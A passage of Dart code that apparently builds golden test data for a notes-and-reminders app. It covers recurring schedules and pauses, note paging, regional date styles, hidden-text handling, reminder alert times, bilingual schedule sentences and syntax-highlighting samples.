      for (final t in c['times'] as List<String>)
        ClockTime.tryParse(t) ?? ClockTime(0, 0),
    ],
    rule: switch (c['rule']) {
      final String rule => Recurrence.parse(rule),
      _ => null,
    },
  );
  final cases = [
    shown('daily', '2026-11-02', [], 'FREQ=DAILY'),
    shown('Monday to Friday', '2026-11-02', [
      '08:00',
    ], 'FREQ=WEEKLY;BYDAY=MO,TU,WE,TH,FR'),
    shown(
      'Monday, Wednesday and Friday',
      '2026-11-02',
      [],
      'FREQ=WEEKLY;BYDAY=MO,WE,FR',
    ),
    shown('twice a day', '2026-11-02', ['08:00', '20:00'], 'FREQ=DAILY'),
    shown(
      'twice a day by the rule',
      '2026-11-02',
      [],
      'FREQ=DAILY;BYHOUR=8,12',
    ),
    shown('every other day', '2026-11-02', [], 'FREQ=DAILY;INTERVAL=2'),
    shown('daily for three days', '2026-11-02', [], 'FREQ=DAILY;COUNT=3'),
    shown(
      'Monday to Friday for a week',
      '2026-11-02',
      [],
      'FREQ=WEEKLY;BYDAY=MO,TU,WE,TH,FR;UNTIL=20261106',
    ),
    shown('weekly at two times', '2026-11-02', [
      '08:00',
      '18:00',
    ], 'FREQ=WEEKLY'),
    shown(
      'every weekday of the month',
      '2026-11-02',
      [],
      'FREQ=MONTHLY;BYDAY=MO,TU,WE,TH,FR',
    ),
    shown('weekly', '2026-11-02', ['10:00'], 'FREQ=WEEKLY'),
    shown('every 7 days', '2026-11-02', [], 'FREQ=DAILY;INTERVAL=7'),
    shown('daily on Mondays only', '2026-11-02', [], 'FREQ=DAILY;BYDAY=MO'),
    shown(
      'every Monday of the month',
      '2026-11-02',
      [],
      'FREQ=MONTHLY;BYDAY=MO',
    ),
    shown(
      'Monday and Thursday every other week',
      '2026-11-05',
      [],
      'FREQ=WEEKLY;INTERVAL=2;BYDAY=MO,TH',
    ),
    shown(
      'the 1st and the 15th',
      '2026-11-01',
      [],
      'FREQ=MONTHLY;BYMONTHDAY=1,15',
    ),
    shown('monthly', '2026-11-02', [], 'FREQ=MONTHLY'),
    shown('yearly', '2026-11-02', [], 'FREQ=YEARLY'),
    shown('a Reminder', '2026-11-02', ['09:00'], null),
  ];
  final routines = [
    {
      ...shown('', '2026-11-17', ['10:00'], null),
      'text': 'Dentist',
    },
    {
      ...shown('', '2026-11-01', ['08:00'], 'FREQ=DAILY'),
      'text': 'Pills',
    },
    {...shown('', '2026-10-06', [], 'FREQ=WEEKLY;BYDAY=TU'), 'text': 'Bins'},
    {
      ...shown('', '2026-01-01', [], 'FREQ=MONTHLY;BYMONTHDAY=1'),
      'text': 'Rent',
    },
    {...shown('', '2025-11-10', [], null), 'text': 'Last year'},
    {
      ...shown('', '2026-12-02', ['19:00'], 'FREQ=WEEKLY'),
      'text': 'Choir',
    },
  ];
  final store = Store.inMemory(clock: () => DateTime.utc(2026, 11, 29, 8));
  final marks = Routines(store);
  for (final r in routines) {
    marks.create(r['text'] as String, schedule(r));
  }
  final days = {
    for (final MapEntry(:key, :value)
        in marks.monthMarks(2026, 11, _utcWall).entries)
      '$key': [for (final row in value) row.note?.text],
  };
  store.close();
  // Bins paused on Monday the 2nd until the 17th, its run on the 10th
  // Done ahead and the 3rd's moved to the 4th by Tomorrow, both in the
  // pause; Choir paused after its run on the 11th until Unpause; Rent,
  // never paused, moved from the 1st of December to the 2nd.
  final pausedRoutines = [
    {...shown('', '2026-10-06', [], 'FREQ=WEEKLY;BYDAY=TU'), 'text': 'Bins'},
    {
      ...shown('', '2026-11-04', ['19:00'], 'FREQ=WEEKLY'),
      'text': 'Choir',
    },
    {
      ...shown('', '2026-01-01', [], 'FREQ=MONTHLY;BYMONTHDAY=1'),
      'text': 'Rent',
    },
  ];
  const madeAt = '2026-11-02T09:00:00.000Z';
  final steps = <Map<String, Object?>>[
    {
      'at': madeAt,
      'do': 'tomorrow',
      'text': 'Bins',
      'occurrence': '2026-11-03',
    },
    {'at': madeAt, 'do': 'done', 'text': 'Bins', 'occurrence': '2026-11-10'},
    {'at': madeAt, 'do': 'pause', 'text': 'Bins', 'backOn': '2026-11-17'},
    {
      'at': madeAt,
      'do': 'tomorrow',
      'text': 'Rent',
      'occurrence': '2026-12-01',
    },
    {
      'at': '2026-11-11T20:00:00.000Z',
      'do': 'pause',
      'text': 'Choir',
      'backOn': null,
    },
  ];
  const pausedNow = '2026-11-29T08:00:00.000Z';
  const from = '2026-11-02';
  // Edits the Routine editor previews: Bins on Thursdays and as a
  // Reminder, Choir on Thursdays, Rent on the 15th.
  final previews = [
    {...shown('', '2026-10-01', [], 'FREQ=WEEKLY;BYDAY=TH'), 'text': 'Bins'},
    {
      ...shown('', '2026-11-05', ['10:00'], null),
      'text': 'Bins',
    },
    {
      ...shown('', '2026-11-05', ['18:00'], 'FREQ=WEEKLY'),
      'text': 'Choir',
    },
    {
      ...shown('', '2026-01-15', [], 'FREQ=MONTHLY;BYMONTHDAY=15'),
      'text': 'Rent',
    },
  ];
  var now = DateTime.parse(madeAt);
  final pausedStore = Store.inMemory(clock: () => now);
  final paused = Routines(pausedStore);
  final ids = <String, String>{};
  for (final r in pausedRoutines) {
    final text = r['text'] as String;
    ids[text] = paused.create(text, schedule(r)).id;
  }
  for (final step in steps) {
    now = DateTime.parse(step['at'] as String);
    final id = ids[step['text']] ?? '';
    final key = step['occurrence'];
    final occurrence = key is String ? Occurrence.tryParse(key) : null;
    final backOn = step['backOn'];
    switch ((step['do'], occurrence)) {
      case ('tomorrow', final o?):
        paused.tomorrow(id, o);
      case ('done', final o?):
        paused.markDone(id, o);
      case ('pause', _):
        paused.pause(
          id,
          _utcWall,
          backOn: backOn is String ? Day.tryParse(backOn) : null,
        );
    }
  }
  now = DateTime.parse(pausedNow);
  final start = Day.tryParse(from) ?? Day(2026, 11, 2);
  List<String> keys(List<Occurrence> occurrences) => [
    for (final o in occurrences) o.key,
  ];
  final pausedDays = {
    for (final MapEntry(:key, :value)
        in paused.monthMarks(2026, 11, _utcWall).entries)
      '$key': [for (final row in value) row.note?.text],
  };
  final next = {
    for (final MapEntry(key: text, value: id) in ids.entries)
      if (paused.byId(id) case final routine?)
        text: keys(paused.nextRunning(routine, start, 3, _utcWall)),
  };
  final previewed = [
    for (final p in previews)
      if (paused.byId(ids[p['text']] ?? '') case final routine?)
        {
          ...p,
          'next': keys(
            paused.pauses.nextOf(
              routine,
              schedule(p),
              start,
              3,
              _utcWall,
              pausedStore.allDayFrom,
            ),
          ),
        },
  ];
  pausedStore.close();
  return {
    'moreThanWeekly': [
      for (final c in cases) {...c, 'more': schedule(c).moreThanWeekly},
    ],
    'month': {
      'year': 2026,
      'month': 11,
      'routines': [
        for (final r in routines)
          {
            'text': r['text'],
            'start': r['start'],
            'times': r['times'],
            'rule': r['rule'],
          },
      ],
      'days': days,
    },
    'paused': {
      'year': 2026,
      'month': 11,
      'madeAt': madeAt,
      'routines': [
        for (final r in pausedRoutines)
          {
            'text': r['text'],
            'start': r['start'],
            'times': r['times'],
            'rule': r['rule'],
          },
      ],
      'steps': steps,
      'now': pausedNow,
      'days': pausedDays,
      'from': from,
      'next': next,
      'previews': [
        for (final p in previewed)
          {
            'text': p['text'],
            'start': p['start'],
            'times': p['times'],
            'rule': p['rule'],
            'next': p['next'],
          },
      ],
    },
  };
}

/// Long Notes read in pages (obf-1240, ADR 0074): texts split into
/// pages, plain and formatted, each page by its lines and its text.
Map<String, Object?> _textPages() {
  String lines(int count, String word) =>
      [for (var i = 1; i <= count; i++) '$word $i'].join('\n');
  final long = 'Ä𝔸 word ' * 120;
  final table = [
    '| a | b |',
    '| --- | --- |',
    for (var i = 0; i < 12; i++) '| $i | $i |',
  ].join('\n');
  final texts = [
    ('', false),
    (lines(30, 'line'), false),
    (lines(31, 'line'), false),
    (lines(60, 'line'), false),
    (
      '${lines(20, 'line')}\n\n${lines(20, 'more')}\n \t\n${lines(20, 'end')}',
      false,
    ),
    ('${lines(3, 'line')}\n\n${lines(40, 'more')}', false),
    ([for (var i = 0; i < 6; i++) long].join('\n'), false),
    ([for (var i = 0; i < 50; i++) 'crlf $i'].join('\r\n'), false),
    ([for (var i = 0; i < 50; i++) 'cr $i'].join('\r'), false),
    ('${lines(40, 'trailing')}\n\n\n\n', false),
    (
      '${lines(20, 'line')}\n```\n${lines(10, 'code')}\n\n```\n${lines(20, 'after')}',
      true,
    ),
    (
      '${lines(20, 'line')}\n```\n${lines(10, 'code')}\n\n```\n${lines(20, 'after')}',
      false,
    ),
    ('${lines(10, 'line')}\n```\n${lines(60, 'open')}', true),
    ('${lines(20, 'line')}\n$table\n${lines(20, 'after')}', true),
    ('${lines(20, 'line')}\n$table\n${lines(20, 'after')}', false),
    (
      '${lines(18, 'line')}\n# Part\n${lines(30, 'more')}\n## Next\n${lines(30, 'end')}',
      true,
    ),
    ('${lines(18, 'line')}\n# Part\n${lines(30, 'more')}', false),
    (
      '${[for (var i = 1; i <= 40; i++) '$i. item $i'].join('\n')}\n\n- a\n  - b\n> quote',
      true,
    ),
  ];
  return {
    'lines': TextPages.lines,
    'width': TextPages.width,
    'slack': TextPages.slack,
    'cases': [
      for (final (text, formatted) in texts)
        {
          'text': text,
          'formatted': formatted,
          'pages': [
            for (final page in TextPages.of(text, formatted: formatted))
              {
                'first': page.first,
                'last': page.last,
                'text': () {
                  final (start, end) = TextPages.span(text, page);
                  return text.substring(start, end);
                }(),
              },
          ],
        },
    ],
  };
}

/// How dates are written in numbers (obf-1328, obf-1377): each date
/// style's value in the log in the order the Settings offer them, the
/// style values read as, as stored or as no app writes them, and the
/// fixed form of every two letters as a region, in capitals and in other
/// cases, null where the language decides.
Map<String, Object?> _dateStyles() {
  final letters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ'.split('');
  return {
    'styles': [for (final style in DateStyle.values) style.wire],
    'reads': [
      for (final value in [
        null,
        '',
        'dmy',
        'd/m/y',
        'ymd',
        'mdy',
        'dym',
        'dmy/',
        'D/M/Y',
        'd/m/y ',
        'd.m.y',
        'language',
        'region',
      ])
        {'value': value, 'style': DateStyle.of(value).wire},
    ],
    'regions': {
      for (final first in letters)
        for (final second in letters)
          '$first$second': dateStyleOfRegion('$first$second')?.wire,
    },
    'cases': [
      for (final region in [
        'gb',
        'Gb',
        'fR',
        'in',
        'de',
        'Us',
        'se',
        'nl',
        '',
        'G',
        'GBR',
        '419',
        'G1',
        'ÜS',
        ' GB',
      ])
        {'region': region, 'style': dateStyleOfRegion(region)?.wire},
    ],
  };
}

/// Formatted Notes holding covered text (obf-1190, ADR 0062), captured
/// in a fresh store, each with a Reminder and a Heads-up: their text as
/// it reads and as it shows, their name, their calendar entry and the
/// texts of their alarm and Heads-up, which a lock screen shows where no
/// tap uncovers it. Those that start with a block read out of a file are
/// named from the first line with words after its header (obf-1234).
Map<String, Object?> _covered() {
  const texts = [
    'Bank PIN ||4711||\nat the **||desk||**',
    '||only covered||',
    '# Wifi\n- pass: ||kiwi 42|| ok',
    'a || b, `||x||` and \\||y||',
    '-----8<--------\n# Extracted text\nRECEIPT 2\\*3\nTotal',
    '\n -----8<-------- \n# Extracted text\n\n||PIN 12|| bank\nnext',
    '-----8<--------\n# Extracted text\n'
        '-----8<--------\n# Extracted text\nA\n'
        '-----8<--------\n# Extracted text\nB',
    '-----8<--------\n# Extracted text\n  \n',
    '-----8<--------\nNo block',
    'Shed\n\n-----8<--------\n# Extracted text\nA',
  ];
  var at = DateTime.utc(2026, 12, 3, 8);
  final store = Store.inMemory(
    clock: () => at,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    final notes = Notes(store);
    final routines = Routines(store);
    final alarms = Alarms(store);
    DateTime wall(DateTime utc) => utc;
    final schedule = Schedule(
      start: Day(2026, 12, 4),
      times: [ClockTime(10, 0)],
    );
    return {
      'notes': [
        for (final text in texts)
          () {
            at = at.add(const Duration(minutes: 1));
            final note = notes.capture(text, format: TextFormats.markdown);
            final routine = routines.spawn(note.id, schedule);
            routines.setHeadsUps(routine.id, [20]);
            return {
              'alarm': alarms
                  .plan(wall)
                  .firstWhere((a) => a.routineId == routine.id)
                  .text,
              'calendarText': note.calendarText,
              'headsUp': alarms
                  .headsUps(wall)
                  .firstWhere((h) => h.routineId == routine.id)
                  .text,
              'screen': note.screenText,
              'shownName': note.shownName,
              'text': text,
              'visible': note.visibleText,
            };
          }(),
      ],
    };
  } finally {
    store.close();
  }
}

Map<String, Object?> _headsUps() {
  const counts = [
    -1,
    0,
    1,
    2,
    4,
    5,
    24,
    30,
    31,
    45,
    720,
    721,
    1440,
    43200,
    43201,
    0x7fffffffffffffff,
  ];
  return {
    'maxMinutes': HeadsUpKeys.maxMinutes,
    'choices': {
      for (final allDay in [false, true])
        allDay ? 'allDay' : 'timed': HeadsUpKeys.choices(allDay: allDay),
    },
    'units': {
      for (final allDay in [false, true])
        allDay ? 'allDay' : 'timed': [
          for (final unit in HeadsUpKeys.units(allDay: allDay)) unit.name,
        ],
    },
    'most': {for (final unit in HeadsUpUnit.values) unit.name: unit.most},
    'minutesOf': [
      for (final allDay in [false, true])
        for (final unit in HeadsUpUnit.values)
          for (final count in counts)
            {
              'allDay': allDay,
              'count': count,
              'minutes': HeadsUpKeys.minutesOf(count, unit, allDay: allDay),
              'unit': unit.name,
            },
    ],
    'read': [
      for (final value in [
        null,
        '',
        '20',
        '1440,20,20',
        '45,90,14400,43200',
        '43201,0,020,+5, 5,abc,-3,0x10,,99999',
      ])
        {'minutes': HeadsUpKeys.read(value), 'value': value},
    ],
    'write': [
      for (final minutes in [
        <int>[],
        [0, -5, 43201],
        [90, 45, 45, 43200, 1],
      ])
        {'minutes': minutes, 'value': HeadsUpKeys.write(minutes)},
    ],
  };
}

/// Schedules as sentences (ADR 0044), on a held day: each schedule of
/// the simple editor written in English and German and read back, more
/// texts read as typed with the parts not understood, and the words
/// suggested at a cursor; then at held moments the relative words of a
/// Reminder read and the quick Reminder chips (#271). Offsets are
/// counted in code points.
Map<String, Object?> _scheduleSentences() {
  final today = Day(2026, 11, 3);
  ClockTime at(int hour, [int minute = 0]) => ClockTime(hour, minute);
  final schedules = [
    SimpleSchedule(const SimpleRepeat.once(), today, [at(9)]),
    SimpleSchedule(const SimpleRepeat.once(), Day(2027, 1, 5), const []),
    SimpleSchedule(const SimpleRepeat.once(), Day(2025, 12, 31), [at(23, 5)]),
    for (final unit in RepeatUnit.values)
      for (final n in [1, 2, 12])
        SimpleSchedule(
          SimpleRepeat.every(n, unit),
          n == 2 ? Day(2026, 12, 1) : today,
          n == 12 ? [at(7, 15), at(19)] : const [],
        ),
    SimpleSchedule(
      SimpleRepeat.weekdays(const {1, 4}, until: Day(2026, 12, 31)),
      today,
      [at(8), at(15)],
    ),
    SimpleSchedule(const SimpleRepeat.weekdays({}), today, const []),
    SimpleSchedule(const SimpleRepeat.weekdays({7}), today, [at(0)]),
    SimpleSchedule(
      const SimpleRepeat.weekdays({1, 2, 3, 4, 5, 6, 7}, count: 10),
      Day(2026, 3, 2),
      const [],
    ),
    for (final day in [1, 15, 29, 31])
      SimpleSchedule(SimpleRepeat.monthDay(day), today, [at(10)]),
    SimpleSchedule(
      SimpleRepeat.monthDay(31, every: 2, until: Day(2027, 6, 30)),
      Day(2026, 1, 31),
      const [],
    ),
    for (final ordinal in [1, 2, 3, 4, -1])
      for (final weekday in [1, 3, 7])
        SimpleSchedule(
          SimpleRepeat.monthWeekday(WeekdayRule(weekday, ordinal)),
          today,
          const [],
        ),
    SimpleSchedule(
      const SimpleRepeat.monthWeekday(WeekdayRule(5, -1), every: 3, count: 1),
      today,
      [at(18)],
    ),
    SimpleSchedule(
      const SimpleRepeat.every(1, RepeatUnit.weeks, count: 4),
      Day(2026, 11, 10),
      [at(0), at(23, 59)],
    ),
    SimpleSchedule(
      const SimpleRepeat.every(1, RepeatUnit.days, count: 99999),
      today,
      const [],
    ),
  ];
  const typed = {
    'en': [
      '',
      '   ',
      'every week',
      'once',
      'Once 12/24 at 7:30',
      'Every mon and thursday at 8:00, until 12/31/27',
      'every 2 month on day 3',
      'Every day from 24.12.',
      'EVERY DAY AT 08:00 AND 09:00, 3 TIMES, 1 time',
      'Every day at 08:00 please',
      'Every day, until',
      'Every day at 25:00',
      'Every 2 wekks at 08:00',
      'Every 2 wekks',
      'Every month on day 32',
      'Every month on the fifth Monday',
      'Every month on the last',
      'Once at 08:00, 09:00, until 12/1',
      'Once, 3 times, once',
      'Weekdays, from 2/29/2028',
      'Weekdays Mon, Thu, until 2/29/2027',
      'Weekdays Mon,, Thu;at 08:00',
      'Every 0 days',
      'Every 123456 days',
      'Every day at 8:5, 008:00, 08:000',
      'Every day, from 13/1, until 1/1/202',
      'Every day, from 1/5, from 2/5, 3 times, until 3/5',
      'hello every day',
      'Every day 🧠 at 08:00',
      'Every day at 08:00 Mon',
      'Jeden Tag',
      'Every day at 7 pm',
      'Every day at 7:30PM, 12 am and 12 pm.',
      'Every day at 13 pm, 0 am, 7:5 pm',
      'Every month on day 15 am',
      'tomorrow',
      'Every day at 19 Uhr',
    ],
    'de': [
      'Einmal',
      'Einmal am 24.12. um 7:30',
      'immer Mo Do um 08:00 bis 31.12.2027',
      'alle 2 wochen, 10mal',
      'Jeden Montag und Freitag',
      'Jedes Jahr ab 1.1.27',
      'Jeden Tag ab 12/24',
      'Jeden Tag ab 31.2.',
      'Jeden Tag 0-mal',
      'Jeden Tag, einmal',
      'Jeden Monat am 15',
      'Jeden Monat am 32.',
      'Alle 2 Monate am zweiten Mittwoch um 08:00 und 09:00',
      'Wochentags Mo., Mi., So.',
      'Wochentags Montag, mittwoch',
      'Jede Woche um 08:00, bis',
      'Täglich um 08:00',
      'Every day',
      'Jeden Tag um 19 Uhr',
      'Jeden Tag um 8:30 UHR.',
      'Jeden Tag um 24 Uhr',
      'Jeden Monat am 15 Uhr',
      'Jeden Tag um 7 pm',
      'morgen',
    ],
  };
  const cursors = {
    'en': [
      '',
      'Ev',
      'Every ',
      'Every 2 w',
      'Every day ',
      'Every month o',
      'Every month on ',
      'Every month on the ',
      'Every month on the first ',
      'Weekdays Tue, T',
      'Weekdays ',
      'Every day at ',
      'Every day at 8',
      'Every day at 8:3',
      'Every day at 24',
      'Every day at 08:00, ',
      'Every day, 3 ',
      'Every day, until ',
      'Once ',
      'Once on 1/1 ',
      'every d',
      'Every day at 08:00 and ',
      'zzz ',
      'T',
      'Tomorrow ',
      'Tonight ',
      'Today e',
      'In ',
      'In 2 ',
      'in a ',
      'in 1 h',
      'Tomorrow 7 pm ',
      'in 3 days ',
      'Tomorrow 7 ',
      'Once on 1/1, 3 ',
      'Once t',
    ],
    'de': [
      '',
      'J',
      'Jeden ',
      'Alle 3 W',
      'Jeden Monat am l',
      'Jeden Monat am ersten M',
      'Jeden Tag, 3 ',
      'Wochentags Mo., D',
      'Wochentags Mo ',
      'Jeden Tag um 08:00, 13:3',
      'Einmal ',
      'Jeden Tag ',
      'H',
      'Heute ',
      'Heute Abend ',
      'Morgen ',
      'In 3 T',
      'in einer ',
      'in 2 St',
    ],
  };
  const relative = {
    'en': [
      'today',
      'Today at 17:00',
      'tonight',
      'tonight 8 pm',
      'TOMORROW',
      'Tomorrow 7 pm',
      'tomorrow at 7:30pm',
      'tomorrow evening',
      'tomorrow night',
      'today evening, at 9 pm',
      'in 30 minutes',
      'in 2 hours',
      'in an hour',
      'In 1 h',
      'in 90 min',
      'in 3 days',
      'in a week',
      'in 2 weeks 9 am',
      'in 1 week at 10:00',
      'in 2 hours at 08:00',
      'in 2 hours 08:00, 09:00',
      'tomorrow 7 pm 8 pm',
      'tomorrow, 3 times',
      'tomorrow until 12/1',
      'tomorrow from 12/1',
      'today 13 pm',
      'today 0 am',
      'today 12 am',
      'today 12 pm',
      'in 0 minutes',
      'in',
      'in 3',
      'in 3 months',
      'in 123456 days',
      'in 99999 weeks',
      'in 99999 minutes',
      'Once tomorrow',
      'Once on tomorrow at 15:00',
      'Once on today evening',
      'Once on tonight 8 pm',
      'Once in 3 days',
      'Every day tomorrow',
      'heute',
      'Every day at 7 pm',
      'tomorrow 🧠 7 pm',
    ],
    'de': [
      'heute',
      'heute Abend',
      'heute Abend um 20:30',
      'Morgen',
      'morgen 19 Uhr',
      'Morgen um 8 Uhr',
      'morgen Abend',
      'morgen 19:30 Uhr.',
      'in 2 Stunden',
      'in einer Minute',
      'in 3 Tagen',
      'in 3 Tage',
      'in einer Woche',
      'in 2 Std.',
      'in 1 h',
      'heute 25 Uhr',
      'heute 25\u00a0Uhr',
      'morgen 19\u202fUhr, einmal',
      'Einmal am morgen um 15:00',
      'Einmal morgen',
      'in 0 Minuten',
      'morgen 7 pm',
      'Einmal am 5.11.',
      'tonight',
      'Jeden Tag um 19 Uhr',
    ],
  };
  int points(String text, int at) => text.substring(0, at).runes.length;
  Object? repeatJson(SimpleRepeat r) => {
    'count': r.count,
    'every': r.every,
    'kind': r.kind.name,
    'monthDay': r.monthDay,
    'nth': r.nth?.toString(),
    'unit': r.unit.name,
    'until': r.until?.toString(),
    'weekdays': r.weekdays.toList()..sort(),
  };
  Object? scheduleJson(SimpleSchedule? s) => s == null
      ? null
      : {
          'repeat': repeatJson(s.repeat),
          'start': s.start.toString(),
          'times': [for (final t in s.times) t.toString()],
        };
  Object? readJson(String locale, String text, [SentenceNow? now]) {
    final read = now == null
        ? readSchedule(text, locale, today)
        : readScheduleAt(text, locale, now);
    return {
      'locale': locale,
      'schedule': scheduleJson(read.schedule),
      'text': text,
      'unknown': [
        for (final r in read.unknown)
          {'end': points(text, r.end), 'start': points(text, r.start)},
      ],
    };
  }

  return {
    'read': [
      for (final MapEntry(key: locale, value: texts) in typed.entries)
        for (final text in texts) readJson(locale, text),
    ],
    'suggested': [
      for (final MapEntry(key: locale, value: texts) in cursors.entries)
        for (final text in texts)
          {
            'cursor': points(text, text.length),
            'locale': locale,
            'suggestions': [
              for (final s in suggestSchedule(text, text.length, locale))
                {
                  'end': points(text, s.end),
                  'start': points(text, s.start),
                  'text': s.text,
                },
            ],
            'text': text,
          },
      // A word in the middle, the cursor in it.
      {
        'cursor': 10,
        'locale': 'en',
        'suggestions': [
          for (final s in suggestSchedule('Every 2 we at 08:00', 10, 'en'))
            {'end': s.end, 'start': s.start, 'text': s.text},
        ],
        'text': 'Every 2 we at 08:00',
      },
    ],
    'relative': [
      for (final now in [
        SentenceNow(today, at(14, 20), at(7, 30)),
        SentenceNow(today, at(19), at(8)),
        SentenceNow(Day(2026, 12, 31), at(23, 30), at(9)),
        SentenceNow(today, at(0), at(6, 15)),
      ])
        {
          'now': {
            'dayStart': now.dayStart.toString(),
            'time': now.time.toString(),
            'today': now.today.toString(),
          },
          'quick': [
            for (final q in quickReminders(now))
              {
                'chip': q.chip.name,
                'day': q.day.toString(),
                'time': q.time.toString(),
              },
          ],
          'read': [
            for (final MapEntry(key: locale, value: texts) in relative.entries)
              for (final text in texts) readJson(locale, text, now),
          ],
        },
    ],
    'today': today.toString(),
    'written': [
      for (final locale in ['en', 'de'])
        for (final schedule in schedules)
          {
            'locale': locale,
            'read': readJson(locale, scheduleSentence(schedule, locale, today)),
            'schedule': scheduleJson(schedule),
            'sentence': scheduleSentence(schedule, locale, today),
          },
    ],
  };
}

/// Code coloured by its language (obf-1036): the built-in grammars, a
/// text in each with its coloured parts, grammars made for the corners
/// of the subset, fence names, guesses and what is refused. Offsets are
/// code points.
Map<String, Object?> _highlight() {
  List<Object> spans(Grammar g, String text) => [
    for (final s in g.colour(text))
      [
        text.substring(0, s.start).runes.length,
        text.substring(0, s.end).runes.length,
        s.colour.name,
      ],
  ];
  const samples = <String, String>{
    'source.shell':
        '#!/bin/bash\n# greet\nname="wörld \$USER"\nif [ -n "\$1" ]; then\n'
        '  echo \'hi\' \$((1 + 2)) | grep -c h # 😀\nfi\nfor f in *.txt; do cat "\$f"; done\n',
    'source.python':
        '#!/usr/bin/env python3\n"""Doc\nstring."""\nimport os\n\n'
        '@cache\ndef add(a: int, b=2) -> int:\n    # sum 😀\n'
        '    return a + b * 0x1F if a else None\n\nclass Foo(Base):\n'
        '    s = f"x{a}" + r\'\\d\' + \'it\\\'s\'\n',
    'source.js':
        'import { a } from "./a.js";\n// note 😀\nconst x = 1_000n, y = 3.5e-2;\n'
        'export async function f(p) {\n  return `v=\${p + 1}`;\n}\n'
        'interface Point { x: number; readonly y?: string }\n/* block\n comment */ let z = null;\r\n',
    'source.rust':
        '//! Doc\nuse std::fmt;\n\n#[derive(Debug)]\npub struct Point<\'a> { x: i32, s: &\'a str }\n\n'
        'fn main() {\n    let r = r#"raw "q""#;\n    println!("{} {}", 0xFF_u8, 1.5e3); // 😀\n'
        '    /* nested? */ if true { return; }\n}\n',
    'source.dart':
        'import \'dart:io\';\n\n/// Doc.\nclass A extends B with C {\n'
        '  final int x = 42;\n  @override\n  String toString() => \'A(\$x, \${x + 1})\';\n}\n'
        'void main() async {\n  var s = r\'\\n\' + """multi\nline""";\n  print(s ?? null); // 😀\n}\n',
    'source.kotlin':
        'package demo\n\nimport kotlin.math.max\n\ndata class P(val x: Int, var y: String?)\n\n'
        'fun main() {\n    val s = "x=\${max(1, 2)} \$name"\n    when (s) { is String -> println(s) }\n'
        '    /* c */ val n = 0x1FL // 😀\n}\n',
    'source.java':
        'package a.b;\n\nimport java.util.List;\n\n@Deprecated\npublic final class Main {\n'
        '    private static final int N = 10;\n    public static void main(String[] args) {\n'
        '        String t = """\n            text block\n            """;\n'
        '        System.out.println("n=" + N + \'c\'); // 😀\n    }\n}\n',
    'source.c++':
        '#include <stdio.h>\n#define N 10\n\n/* block */\nint main(void) {\n'
        '    const char *s = "a\\tb";\n    for (int i = 0; i < N; ++i) printf("%d\\n", i);\n'
        '    return 0; // 😀\n}\ntemplate <typename T> class V : public std::vector<T> {};\n',
    'source.go':
        'package main\n\nimport "fmt"\n\ntype T struct{ X int }\n\n'
        'func (t *T) Add(n int) int {\n\treturn t.X + n // 😀\n}\n\n'
        'func main() {\n\ts := `raw\nstring`\n\tfmt.Println(s, 3.14, true, nil)\n}\n',
    'source.sql':
        '-- report 😀\nSELECT id, COUNT(*) AS n\nFROM notes n\nwhere n.text LIKE \'%it\'\'s%\'\n'
        '  AND n.made > 10\nGROUP BY id;\n/* block\n */ insert into t values (1, NULL);\n',
    'source.json':
        '{\n  "name": "Old Brain Fix",\n  "n": -1.5e3,\n  "ok": true,\n'
        '  "none": null,\n  "list": [1, "two \\u00e9 😀", false]\n}\n',
    'source.yaml':
        '%YAML 1.2\n---\n# config 😀\nname: Old Brain Fix\nversion: 0.7.0\n'
        'list:\n  - "quoted \\n"\n  - \'single\'\n  - &anchor 42\nref: *anchor\n'
        'flag: true\nblock: |\n  text\n  more\n',
    'text.xml':
        '<?xml version="1.0"?>\n<!-- note 😀 -->\n<root a="1" b=\'2\'>\n'
        '  <item>Tom &amp; Jerry</item>\n  <![CDATA[ <raw> ]]>\n  <br/>\n</root>\n',
    'source.css':
        '/* theme 😀 */\n@media (max-width: 600px) {\n  body > .main #id {\n'
        '    color: #fff;\n    margin: 0 auto 1.5em;\n    font-family: "Inter", sans-serif;\n  }\n}\n',
    'text.html.markdown':
        '# Title\n\nSome *em* and **strong** text with `code` 😀.\n\n'
        '> quoted\n\n- item\n1. first\n\n```rust\nfn x() {}\n```\n\n'
        '[link](https://example.org) and ## not heading\n## Second\n',
  };
  final grammars = Grammars.builtIn;
  // Grammars made for the subset's corners.
  final corners = <(String, String, String)>[
    (
      'captures in alternatives, a prototype and meta scopes',
      'name: Corners\nscope: source.corners\ncontexts:\n'
          '  prototype:\n    - match: \'#.*\'\n      scope: comment.line\n'
          '  main:\n'
          '    - match: \'(?:(let)|(var))\\s+(\\w+)\'\n'
          '      captures:\n        1: keyword.let\n        2: storage.type.var\n'
          '        3: variable.parameter\n'
          '    - match: \'"\'\n      push: string\n'
          '  string:\n    - meta_scope: string.quoted\n'
          '    - meta_content_scope: meta.inside\n'
          '    - match: \'\\\\.\'\n      scope: constant.character.escape\n'
          '    - match: \'"\'\n      pop: true\n',
      'let a = "x\\"y" # c\nvar éb = 1\nlet\tc\n"open\nstill"',
    ),
    (
      '(?i), (?x), \\b and . on non-ASCII, \$ before the break, set and anonymous contexts',
      'name: Flags\nscope: source.flags\nvariables:\n  id: \'[a-z_]\\w*\'\n'
          '  call: \'{{id}}(?=\\()\'\ncontexts:\n  main:\n'
          '    - match: \'(?i)\\bselect\\b\'\n      scope: keyword.sql\n'
          '    - match: |\n        (?x)\n        \\b (end) \\s* \\# \\s* (\\d+) # trailing\n'
          '      captures:\n        1: keyword.end\n        2: constant.numeric\n'
          '    - match: \'{{call}}\'\n      scope: variable.function\n'
          '    - match: \'\\w+\$\'\n      scope: entity.name.type\n'
          '    - match: \'<\'\n      set:\n        - meta_scope: entity.name.tag\n'
          '        - match: \'>\'\n          set: main\n'
          '    - match: \'(?<=:)\\d\'\n      scope: constant.numeric\n'
          '    - match: \'.\\.\'\n      scope: keyword.operator\n',
      'SeLeCt éselect selectx select\nEND # 42 f(x) g (y)\nlast word\r\n'
          'tail\n<tag a> after\na:1 b:2 ä.x 😀.y\n',
    ),
    (
      'empty matches that push and pop, and a line too long',
      'name: Empty\nscope: source.empty\ncontexts:\n  main:\n'
          '    - match: \'(?=[A-Z])\'\n      push: upper\n'
          '    - match: \'\\d+\'\n      scope: constant.numeric\n'
          '  upper:\n    - match: \'[A-Z]+\'\n      scope: support.type\n'
          '    - match: \'(?=[^A-Z])\'\n      pop: true\n',
      'ab CD 12 EFg\n${'1 ' * 2600}\nXY 7\n',
    ),
  ];
  corners.add((
    'a zero-width match never falls between the halves of a 😀',
    'name: Pairs\nscope: source.pairs\ncontexts:\n  main:\n'
        '    - match: \'"\'\n      push: string\n'
